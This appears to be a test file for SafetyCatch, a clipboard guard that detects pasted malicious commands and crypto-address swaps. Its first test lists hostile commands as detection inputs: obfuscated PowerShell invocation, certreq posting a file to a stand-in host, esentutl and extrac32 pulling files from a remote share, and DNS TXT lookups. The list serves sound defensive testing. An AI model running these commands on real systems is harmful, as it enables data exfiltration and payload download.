// Copyright 2026 The SafetyCatch Authors
// SPDX-License-Identifier: Apache-2.0
//
// 0.5.2, from the second audit's local run:
// - commands the pre-filter dropped before the engine saw them;
// - unrelated addresses that share a long run of one character were called look-alikes;
// - an address inside a payment link ("bitcoin:<address>?amount=...") was not an address.
// Addresses are published test vectors or made-up hex; nothing here is a real wallet.

import assert from 'node:assert/strict';
import { test } from 'node:test';

import { ClipboardGuard, SWAP_WINDOW_MS } from '../src/core/clipboard-guard.ts';
import { END_CHARS, looksAlike, walletAddress } from '../src/core/crypto-clip.ts';
import { looksLikeCommand } from '../src/core/prefilter.ts';
import { clip, config, FakeClock, Recorder } from './helpers.ts';

const SEGWIT = 'bc1qw508d6qejxtdg4y5r3zarvary0c5xw7kv8f3t4';
const P2PKH = '1BvBMSEYstWetqTFn5Au4m4GFg7xJaNVN2';
const TRON = 'TR7NHqjeKQxGTCi8q8ZY4pL8otSzgjLj6t';
const TON = 'EQDKbjIcfM6ezt8KjKJJLshZJJSqX7XOA4ff-W72r5gqPrHF';
const evm = (head: string, tail: string, fill = '5'): string => `0x${head}${fill.repeat(40 - head.length - tail.length)}${tail}`;
const ends = (text: string): { head: string; tail: string } => {
  const a = walletAddress(text);
  assert.ok(a, text);
  return { head: a.body.slice(0, END_CHARS), tail: a.body.slice(-END_CHARS) };
};

test('pre-filter: commands that used to be dropped now reach the engine', () => {
  const hidden = ['$ExecutionContext', 'InvokeCommand', 'InvokeScript'].join('.');
  for (const text of [
    `${hidden}($x)`,
    '[RunspaceFactory]::CreateRunspace()',
    'New-Object IO.Compression.DeflateStream($s, 0)',
    'Get-Clipboard | Out-File a.txt',
    'certreq -Post -config https://example.test/ c:\\a.txt',
    'esentutl /y \\\\203.0.113.5\\a\\b.dat /d c:\\b.dat',
    'extrac32 /Y /C \\\\203.0.113.5\\share\\a.cab c:\\a.txt',
    'dig +short TXT a.example.test',
    'dig @203.0.113.5 a.example.test',
  ]) {
    assert.equal(looksLikeCommand(text).pass, true, text);
  }
});

test('pre-filter: ordinary sentences with "dig" stay out', () => {
  for (const text of ['We will dig the garden on Saturday', 'I really dig this song', 'Dig in, dinner is ready']) assert.equal(looksLikeCommand(text).pass, false, text);
});

test('look-alike: a shared run of one character does not make two addresses alike', () => {
  // two unrelated zero-prefixed contract addresses
  assert.equal(looksAlike(ends(evm('00000000a1', 'c3d4e5', '7')), ends(evm('00000000f9', '9b8a71', '2'))), false);
  // two unrelated ids that end in a run of one character
  assert.equal(looksAlike(ends(evm('a1b2c3', 'ffffffff', '4')), ends(evm('9d8e7f', 'ffffffff', '6'))), false);
  // a real look-alike of a zero-prefixed address still counts: the other end matches in full
  assert.equal(looksAlike(ends(evm('00000000a1', 'c3d4e5', '7')), ends(evm('00000000f9', 'c3d4e5', '2'))), true);
  // and what follows a shared run still counts with the other end
  assert.equal(looksAlike(ends(evm('0000a1b', '713d4e5', '7')), ends(evm('0000a1f', '923d4e5', '2'))), false, 'two after the run, five at the end: 2 < 3');
  // ordinary look-alikes are unchanged
  assert.equal(looksAlike(ends(evm('a1b2c3', '3f1e9b', '0')), ends(evm('a1b2c3', '77aa11', '8'))), true);
  assert.equal(looksAlike(ends(evm('a1b', '1e9b', '0')), ends(evm('a1b', '1e9b', '8'))), true);
  assert.equal(looksAlike(ends(evm('a1b', 'e9b', '0')), ends(evm('a1b', 'e9b', '8'))), false);
});

test('TON: the third character is not part of what is compared', () => {
  const a = walletAddress(TON);
  assert.equal(a?.family, 'ton');
  assert.equal(a?.body, TON.slice(3));
});

test('payment links hold the same address as the bare text', () => {
  const bare = walletAddress(SEGWIT);
  for (const link of [`bitcoin:${SEGWIT}`, `bitcoin:${SEGWIT}?amount=0.1&label=shop`, `BITCOIN:${SEGWIT.toUpperCase()}?amount=0.1`, ` bitcoin:${SEGWIT} `]) {
    const a = walletAddress(link);
    assert.equal(a?.family, 'bitcoin', link);
    assert.equal(a?.canonical, bare?.canonical, link);
  }
  assert.equal(walletAddress(`bitcoin:${P2PKH}?amount=1`)?.canonical, P2PKH);
  assert.equal(walletAddress(`tron:${TRON}`)?.family, 'tron');
  const e = evm('a1b2c3', '3f1e9b', '0');
  assert.equal(walletAddress(`ethereum:${e}@1?value=1e18`)?.canonical, e);
  assert.equal(walletAddress(`ethereum:pay-${e}`)?.canonical, e);
  assert.equal(walletAddress(`ton://transfer/${TON}?amount=1000`)?.canonical, walletAddress(TON)?.canonical);
});

test('payment links: wrong checksum, wrong family and other schemes are not addresses', () => {
  const bad = `${SEGWIT.slice(0, -1)}${SEGWIT.endsWith('4') ? '5' : '4'}`;
  assert.equal(walletAddress(`bitcoin:${bad}?amount=0.1`), null);
  assert.equal(walletAddress(`bitcoin:${TRON}`), null, 'a Tron address in a bitcoin link');
  assert.equal(walletAddress(`mailto:${SEGWIT}`), null);
  assert.equal(walletAddress(`https://example.test/${SEGWIT}`), null);
  assert.equal(walletAddress(`bitcoin:${SEGWIT} and some words`), null);
  assert.equal(walletAddress(`bitcoin:${SEGWIT}?${'x'.repeat(600)}`), null, 'far too long');
});

test('a payment link replaced by another bare address a moment later is a swap', async () => {
  const rec = new Recorder();
  const clock = new FakeClock();
  const guard = new ClipboardGuard({ analyze: rec.analyze, setClipboardText: rec.setClipboardText, notify: rec.notify, log: rec.log, now: clock.now, config: () => config(), locale: () => 'en', report: () => undefined });
  assert.equal((await guard.handle(clip(`bitcoin:${SEGWIT}?amount=0.1`, { seq: 4 }))).action, 'coin');
  clock.advance(Math.min(300, SWAP_WINDOW_MS - 1));
  const outcome = await guard.handle(clip(P2PKH, { seq: 5 }));
  assert.deepEqual(outcome.rules, ['coin.swap']);
});
